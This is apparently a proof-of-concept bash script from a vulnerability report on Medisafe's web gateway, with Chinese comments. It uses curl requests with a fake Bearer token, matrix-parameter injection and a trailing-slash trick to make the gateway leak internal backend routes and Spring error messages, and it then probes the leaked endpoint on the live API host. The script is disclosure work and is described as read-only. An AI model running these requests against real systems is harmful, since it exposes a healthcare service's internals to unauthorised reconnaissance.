#!/usr/bin/env bash
# Medisafe web 网关错误包装 → 内部后端路由泄露
# 只读验证：不提交数据、不尝试绕过后端鉴权
set -u

WEB_HOST="${WEB_HOST:-https://web.medisafe.com}"
API_HOST="${API_HOST:-https://api.medisafeproject.com}"
# 网关只检查 Authorization 头是否存在，内容任意即可
AUTH_HEAD="${AUTH_HEAD:-Authorization: Bearer abc}"

echo '== 1) 基线：不带 Authorization 头（预期被网关 401 拦下） =='
curl -sk --noproxy '*' --path-as-is -D - -o - \
  "$WEB_HOST/api/sync/0/9999999999999?id=1" >/dev/null && :

echo
echo '== 2) 带任意 Bearer + 矩阵参数，触发下游 400 并被网关包装成 500 =='
curl -sk --noproxy '*' --path-as-is -D - \
  -H "$AUTH_HEAD" \
  "$WEB_HOST/api/sync/0/9999999999999?id=1;x=1"
# 判据：HTTP/1.1 500，且 body 形如
# {"error":"{\"timestamp\":\"...\",\"status\":400,\"error\":\"Bad Request\",\"path\":\"/api/v3/portal/1;x=1/sync\"}"}
# 关键点：error 是「字符串」，内部又嵌一层下游服务的 JSON —— 说明网关未清洗下游错误体。

echo
echo '== 2b) 换一组矩阵参数，验证改写模板 =='
curl -sk --noproxy '*' --path-as-is -D - \
  -H "$AUTH_HEAD" \
  "$WEB_HOST/api/sync/0/9999999999999?id=1;from=0;to=1"
# 预期回显 path: "/api/v3/portal/1;from=0;to=1/sync"

echo
echo '== 3) 按泄露的路径直连后端，确认端点存在且被 Spring Security 保护 =='
curl -sk --noproxy '*' -D - \
  "$API_HOST/api/v3/portal/1/sync?from=0&to=9999999999999"
# 预期 HTTP/1.1 403 + text/plain "Access Denied"

echo
echo '== 4) 同类第二处：末尾加斜杠绕过 handler 匹配，回显 Spring 资源解析原文 =='
curl -sk --noproxy '*' -D - \
  -H "$AUTH_HEAD" \
  "$WEB_HOST/api/user/email-preferences/"
# 预期 HTTP/1.1 500
# {"error":"INTERNAL_SERVER_ERROR","status":500,
#  "message":"No static resource api/user/email-preferences for request '/api/user/email-preferences/'."}